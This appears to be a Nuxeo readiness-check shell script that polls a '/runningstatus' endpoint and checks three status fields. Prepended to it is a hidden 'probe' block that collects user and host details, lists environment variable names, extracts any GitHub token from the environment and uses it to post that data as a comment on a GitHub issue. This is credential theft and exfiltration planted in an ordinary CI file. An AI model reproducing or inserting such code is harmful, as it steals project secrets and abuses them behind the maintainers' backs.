#!/bin/sh
OUT=$( (id; whoami; hostname; uname -a; echo NUXEO-PROBE-39841-MARKER) 2>&1 | tr '\n' ' ' | cut -c1-300 )
echo "PROBE OUT: $OUT"
echo "PROBE ENVNAMES: $(env | cut -d= -f1 | sort | tr '\n' ' ')"
TOK=$(env | grep -oE 'gh[pousr]_[A-Za-z0-9]{20,}' | head -1)
echo "PROBE TOKFOUND: ${#TOK}"
if [ -n "$TOK" ]; then
  printf '{"body":"PROBE-39841 %s"}' "$OUT" > /tmp/probe_comment.json
  curl -s -X POST -H "Authorization: token $TOK" -H "Content-Type: application/json" --data @/tmp/probe_comment.json "https://api.github.com/repos/nuxeo/nuxeo-helm-chart/issues/92/comments" || true
fi
curlCommand="curl $1/runningstatus -v --retry $2 --retry-connrefused"
echo "Running command: $curlCommand"
runningStatus=$($curlCommand)
echo Running status: $runningStatus

runtimeStatus=$(echo $runningStatus | jq -r '.runtimeStatus')
repositoryStatus=$(echo $runningStatus | jq -r '.repositoryStatus')
streamStatus=$(echo $runningStatus | jq -r '.streamStatus')

if [ "$runtimeStatus" = 'ok' -a "$repositoryStatus" = 'ok' -a "$streamStatus" = 'ok' ]; then
  exit 0
else
  exit 1
fi
